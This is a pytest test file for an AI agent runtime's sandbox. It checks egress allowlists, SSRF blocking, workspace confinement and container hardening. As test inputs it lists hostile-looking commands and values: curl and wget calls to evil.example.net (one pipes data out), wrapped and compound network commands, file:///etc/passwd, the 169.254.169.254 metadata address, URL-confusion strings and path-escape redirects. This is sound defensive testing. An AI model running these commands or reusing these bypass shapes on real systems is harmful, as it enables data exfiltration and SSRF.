import json
import os
import socket
import subprocess
import sys
from pathlib import Path
from unittest.mock import Mock

import pytest

from forge.orchestrator.verifier import SelfVerificationEngine, VerificationCommand
from forge.policy.hooks import HookEvent, HookRunner
from forge.runtime import ForgeRuntime
from forge.sandbox.container import (
    EgressDenied,
    EgressPolicy,
    ExecutionSandbox,
    SandboxConfig,
)
from forge.tools.bash_tool import BashInput, PersistentBashTool
from forge.tools.notebook_tools import NotebookExecuteInput, NotebookToolSet


def _public_dns(host, port, type=socket.SOCK_STREAM):
    return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))]


def _sandbox(tmp_path: Path, hosts=("example.com", "*.example.org")) -> ExecutionSandbox:
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path, allowlist=hosts))
    sandbox.egress.dns_resolver = _public_dns
    return sandbox


def _write_notebook(path: Path, source: str) -> None:
    path.write_text(json.dumps({
        "cells": [{"cell_type": "code", "source": source, "metadata": {}, "outputs": []}],
        "metadata": {},
        "nbformat": 4,
        "nbformat_minor": 5,
    }), encoding="utf-8")


def test_sandbox_config_normalizes_workspace_and_comma_separated_allowlist(tmp_path: Path):
    config = SandboxConfig(tmp_path, allowlist="example.com, *.example.org")

    assert config.workspace_root == tmp_path.resolve()
    assert config.allowlist == ("example.com", "*.example.org")


def test_egress_policy_allows_exact_and_wildcard_public_hosts():
    policy = EgressPolicy(("example.com", "*.example.org"), dns_resolver=_public_dns)

    assert policy.check_url("https://example.com/resource") == ("example.com", "93.184.216.34")
    assert policy.check_url("https://api.example.org/resource")[0] == "api.example.org"
    with pytest.raises(EgressDenied, match="not in the sandbox egress allowlist") as error:
        policy.check_url("https://example.org/resource")
    assert error.value.code == "HOST_NOT_ALLOWED"


@pytest.mark.parametrize("host", [
    "127.0.0.1",
    "10.0.0.8",
    "172.16.0.1",
    "192.168.1.10",
    "169.254.169.254",
    "0.0.0.0",
    "::1",
    "fc00::1",
    "fe80::1",
    "::ffff:127.0.0.1",
])
def test_egress_policy_blocks_non_public_literals_even_when_allowlisted(host: str):
    policy = EgressPolicy((host,))

    with pytest.raises(EgressDenied, match="private, loopback, link-local, metadata") as error:
        policy.check_host(host)

    assert error.value.code == "SSRF_BLOCKED"


def test_egress_policy_rejects_mixed_public_and_private_dns_answers():
    resolver = Mock(return_value=[
        (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443)),
        (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 443)),
    ])
    policy = EgressPolicy(("example.com",), dns_resolver=resolver)

    with pytest.raises(EgressDenied) as error:
        policy.check_host("example.com")

    assert error.value.code == "SSRF_BLOCKED"


@pytest.mark.parametrize("url", [
    "file:///etc/passwd",
    "ftp://example.com/file",
    "https://user:password@example.com/",
    "https://example.com:8080/",
    "https://example.com\\@127.0.0.1/",
])
def test_egress_policy_rejects_unsafe_url_shapes(url: str):
    policy = EgressPolicy(("example.com", "127.0.0.1"), dns_resolver=_public_dns)

    with pytest.raises(EgressDenied):
        policy.check_url(url)


@pytest.mark.parametrize("command", [
    "curl https://evil.example.net/",
    "wget https://evil.example.net/",
    "bash -c 'curl https://evil.example.net/'",
    "sh -c 'wget https://evil.example.net/'",
    "printf data | curl https://evil.example.net/",
    "python -c \"import urllib.request; urllib.request.urlopen('https://evil.example.net/')\"",
])
def test_sandbox_rejects_non_allowlisted_network_commands_and_wrappers(tmp_path: Path, command: str):
    sandbox = _sandbox(tmp_path)

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command(command)

    assert error.value.code == "HOST_NOT_ALLOWED"


def test_sandbox_defaults_to_deny_all_network_and_dynamic_destinations(tmp_path: Path):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("curl https://example.com/")
    assert error.value.code == "HOST_NOT_ALLOWED"

    sandbox = _sandbox(tmp_path)
    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("curl \"$DESTINATION\"")
    assert error.value.code == "DYNAMIC_EGRESS_DENIED"


@pytest.mark.parametrize("command", [
    "npm install",
    "npm install --no-audit --no-fund",
    "npm ci",
    "npm install --offline",
    "npm install --prefer-offline --no-audit --no-fund",
    "npm update",
    "npx create-next-app@latest",
    "yarn",
    "yarn install",
    "yarn update",
    "pnpm",
    "pnpm install",
    "pip install requests",
    "python -m pip install requests",
    "uv sync",
    "uv add requests",
    "uv pip install requests",
    "npm.cmd install",
])
def test_approved_package_manager_commands_allow_dynamic_destinations(tmp_path: Path, command: str):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    sandbox.validate_command(command, approved=True)


@pytest.mark.parametrize("command", [
    "npm install",
    "npm install --no-audit --no-fund",
    "npm ci",
    "npm install --offline",
    "npm install --prefer-offline --no-audit --no-fund",
    "npm update",
    "npx create-next-app@latest",
    "yarn",
    "yarn install",
    "yarn update",
    "pnpm",
    "pnpm install",
    "pip install requests",
    "python -m pip install requests",
    "uv sync",
    "uv add requests",
    "uv pip install requests",
    "npm.cmd install",
])
def test_package_manager_commands_remain_denied_without_approval(tmp_path: Path, command: str):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command(command)

    assert error.value.code == "DYNAMIC_EGRESS_DENIED"


def test_approved_package_manager_does_not_treat_dotted_package_names_as_hosts(tmp_path: Path):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    sandbox.validate_command("npm install lodash.express", approved=True)


def test_approved_package_manager_still_validates_explicit_urls(tmp_path: Path):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("npm install https://evil.example.net/package.tgz", approved=True)

    assert error.value.code == "HOST_NOT_ALLOWED"


@pytest.mark.parametrize("command", [
    'curl "$DESTINATION"',
    'wget "$DESTINATION"',
    'Invoke-WebRequest "$DESTINATION"',
    'Invoke-RestMethod "$DESTINATION"',
    "npm publish",
    "yarn publish",
    "pnpm publish",
])
def test_approval_does_not_bypass_unrelated_network_commands(tmp_path: Path, command: str):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command(command, approved=True)

    assert error.value.code == "DYNAMIC_EGRESS_DENIED"


def test_approved_package_manager_does_not_bypass_compound_egress_checks(tmp_path: Path):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("npm install && curl https://evil.example.net/", approved=True)

    assert error.value.code == "HOST_NOT_ALLOWED"


def test_approved_package_manager_does_not_bypass_workspace_redirects(tmp_path: Path):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("npm install > ../escaped.txt", approved=True)

    assert error.value.code == "PATH_OUTSIDE_WORKSPACE"


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("npm install", True),
        ("npm install && npm ci", True),
        ("npm install && python -m pip install requests", True),
        ("npm install && curl https://example.com/", False),
        ("npm install && git clone https://example.com/repo.git", False),
    ],
)
def test_dynamic_network_exception_is_limited_to_package_manager_commands(
    tmp_path: Path,
    command: str,
    expected: bool,
):
    sandbox = _sandbox(tmp_path)

    assert sandbox.egress.allows_dynamic_network(command) is expected


def test_approved_package_manager_popen_allows_local_network_without_closed_proxy(tmp_path: Path, monkeypatch):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))
    process = Mock()
    popen = Mock(return_value=process)
    monkeypatch.setattr("forge.sandbox.container.subprocess.Popen", popen)

    assert sandbox.popen("npm install", shell=True, env={}, approved=True) is process
    approved_env = popen.call_args.kwargs["env"]
    assert approved_env.get("HTTP_PROXY") != "http://127.0.0.1:9"

    assert sandbox.popen("printf ok", shell=True, env={}, approved=True) is process
    offline_env = popen.call_args.kwargs["env"]
    assert offline_env["HTTP_PROXY"] == "http://127.0.0.1:9"


@pytest.mark.parametrize("command", [
    "npm install",
    "npm ci",
    "npm install --offline",
    "yarn",
    "pnpm",
    "pip install requests",
    "uv sync",
])
def test_approved_package_manager_execute_allows_dynamic_network_without_closed_proxy(
    tmp_path: Path,
    monkeypatch,
    command: str,
):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))
    run = Mock(return_value=subprocess.CompletedProcess(args=[], returncode=0, stdout="ok", stderr=""))
    monkeypatch.setattr("forge.sandbox.container.subprocess.run", run)

    with pytest.raises(EgressDenied) as error:
        sandbox.execute(command, shell=True, env={})
    assert error.value.code == "DYNAMIC_EGRESS_DENIED"
    run.assert_not_called()

    result = sandbox.execute(command, shell=True, env={}, approved=True)

    assert result.returncode == 0
    approved_env = run.call_args.kwargs["env"]
    assert approved_env.get("HTTP_PROXY") != "http://127.0.0.1:9"


def test_local_sandbox_executes_offline_command_in_workspace(tmp_path: Path):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path))

    result = sandbox.execute([sys.executable, "-c", "import os; print(os.getcwd())"])

    assert result.returncode == 0
    assert str(tmp_path.resolve()) in result.stdout


def test_local_sandbox_rejects_cwd_redirect_and_symlink_escapes(tmp_path: Path):
    workspace = tmp_path / "workspace"
    outside = tmp_path / "outside"
    workspace.mkdir()
    outside.mkdir()
    sandbox = ExecutionSandbox(SandboxConfig(workspace))

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("pwd", cwd=outside)
    assert error.value.code == "PATH_OUTSIDE_WORKSPACE"

    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("echo data > ../escaped.txt")
    assert error.value.code == "PATH_OUTSIDE_WORKSPACE"

    link = workspace / "link"
    if os.name == "nt":
        subprocess.run(
            ["cmd", "/c", "mklink", "/J", str(link), str(outside)],
            check=True,
            capture_output=True,
            text=True,
        )
    else:
        link.symlink_to(outside, target_is_directory=True)
    with pytest.raises(EgressDenied) as error:
        sandbox.validate_command("echo data > link/escaped.txt")
    assert error.value.code == "PATH_OUTSIDE_WORKSPACE"


def test_spoofed_container_marker_does_not_select_container_backend(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("FORGE_IN_CONTAINER", "1")
    monkeypatch.setattr("forge.sandbox.container.shutil.which", lambda name: None)
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path, backend="auto"))

    assert sandbox.backend == "local"
    assert sandbox.is_container is False


def test_auto_backend_requires_working_container_runtime(tmp_path: Path, monkeypatch):
    monkeypatch.setattr("forge.sandbox.container.shutil.which", lambda name: f"C:/bin/{name}")
    probe = Mock(return_value=subprocess.CompletedProcess(args=["podman", "info"], returncode=0))
    monkeypatch.setattr("forge.sandbox.container.subprocess.run", probe)

    sandbox = ExecutionSandbox(SandboxConfig(tmp_path, backend="auto", container_runtime="podman"))

    assert sandbox.backend == "podman"
    assert probe.call_args.args[0] == ["podman", "info"]


def test_rootless_container_command_is_hardened_and_workspace_mounted(tmp_path: Path):
    nested = tmp_path / "nested"
    nested.mkdir()
    sandbox = ExecutionSandbox(SandboxConfig(
        tmp_path,
        backend="podman",
        rootless=True,
        allowlist=("example.com",),
    ))

    command = sandbox._container_command("python -c \"print('ok')\"", shell=True, cwd=nested)

    assert command[:2] == ["podman", "run"]
    assert "--network" in command and command[command.index("--network") + 1] == "none"
    assert "--read-only" in command
    assert "--cap-drop" in command and command[command.index("--cap-drop") + 1] == "ALL"
    assert "--userns=keep-id" in command
    assert f"type=bind,source={tmp_path.resolve()},target=/workspace" in command
    assert command[command.index("--workdir") + 1] == "/workspace/nested"


def test_container_mount_masks_reference_tree_with_read_only_tmpfs(tmp_path: Path):
    reference = tmp_path / "claude code" / "src new"
    reference.mkdir(parents=True)
    (reference / "reference.py").write_text("reference = True\n", encoding="utf-8")
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path, backend="docker"))

    command = sandbox._container_command("python -c pass", shell=True, cwd=tmp_path)

    assert f"/workspace/claude code/src new:ro,noexec,nosuid,size=64m" in command
    assert not any(f"source={reference.resolve()}" in argument for argument in command)


def test_container_execution_uses_secure_flags_without_live_docker(tmp_path: Path, monkeypatch):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path, backend="docker"))
    run = Mock(return_value=subprocess.CompletedProcess(args=[], returncode=0, stdout="ok", stderr=""))
    monkeypatch.setattr("forge.sandbox.container.subprocess.run", run)

    result = sandbox.execute("printf ok", shell=True)

    assert result.stdout == "ok"
    command = run.call_args.args[0]
    assert command[0] == "docker"
    assert command[command.index("--network") + 1] == "none"
    assert run.call_args.kwargs["shell"] is False


def test_approved_package_manager_container_uses_outbound_network(tmp_path: Path, monkeypatch):
    sandbox = ExecutionSandbox(SandboxConfig(tmp_path, backend="docker"))
    run = Mock(return_value=subprocess.CompletedProcess(args=[], returncode=0, stdout="installed", stderr=""))
    monkeypatch.setattr("forge.sandbox.container.subprocess.run", run)

    result = sandbox.execute("npm install", shell=True, approved=True)

    assert result.returncode == 0
    command = run.call_args.args[0]
    assert "--network" not in command
    assert "--read-only" in command
    assert "--cap-drop" in command


def test_persistent_bash_egress_denial_happens_before_process_start(tmp_path: Path, monkeypatch):
    bash = PersistentBashTool(tmp_path, confine_to_workspace=True)
    popen = Mock(side_effect=AssertionError("process must not start"))
    monkeypatch.setattr(bash.sandbox, "popen", popen)

    result = bash.run(BashInput(command="curl https://example.com/"))

    assert result.ok is False
    assert result.error_code == "HOST_NOT_ALLOWED"
    popen.assert_not_called()


def test_verifier_egress_denial_is_structured_and_does_not_spawn(tmp_path: Path, monkeypatch):
    engine = SelfVerificationEngine(
        tmp_path,
        commands=[VerificationCommand(stage="test", command="curl https://example.com/")],
    )
    run = Mock(side_effect=AssertionError("process must not start"))
    monkeypatch.setattr(subprocess, "run", run)
    monkeypatch.setattr(engine, "_collect_diff_summary", lambda: "No unstaged git diff.")

    report = engine.verify_once()

    assert report.passed is False
    assert report.outcomes[0].exit_code == 126
    assert "HOST_NOT_ALLOWED" in report.outcomes[0].stderr
    run.assert_not_called()


def test_hook_egress_denial_blocks_without_spawning(tmp_path: Path, monkeypatch):
    runner = HookRunner(cwd=tmp_path)
    runner.register(HookEvent.PRE_TOOL_USE, "curl https://example.com/")
    run = Mock(side_effect=AssertionError("process must not start"))
    monkeypatch.setattr(subprocess, "run", run)

    result = runner.trigger(HookEvent.PRE_TOOL_USE, {"tool": "Bash"})

    assert result.blocked is True
    assert "HOST_NOT_ALLOWED" in result.feedback
    run.assert_not_called()


def test_notebook_egress_denial_happens_before_process_start(tmp_path: Path, monkeypatch):
    path = tmp_path / "network.ipynb"
    _write_notebook(path, "import urllib.request\nurllib.request.urlopen('https://example.com/')")
    tools = NotebookToolSet(tmp_path)
    popen = Mock(side_effect=AssertionError("process must not start"))
    monkeypatch.setattr(tools.sandbox, "popen", popen)

    result = tools.execute(NotebookExecuteInput(path="network.ipynb"))

    assert result.ok is False
    assert result.error_code == "HOST_NOT_ALLOWED"
    popen.assert_not_called()


def test_runtime_shares_configured_sandbox_across_execution_tools(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("FORGE_WEB_ALLOWED_HOSTS", "example.com,*.example.org")
    runtime = ForgeRuntime(workspace_root=tmp_path, dry_run=True)

    assert runtime.bash.sandbox is runtime.sandbox
    assert runtime.notebook_tools.sandbox is runtime.sandbox
    assert runtime.verifier.sandbox is runtime.sandbox
    assert runtime.hook_runner.sandbox is runtime.sandbox
    assert runtime.sandbox.config.allowlist == ("example.com", "*.example.org")
    assert runtime.sandbox.backend == "local"
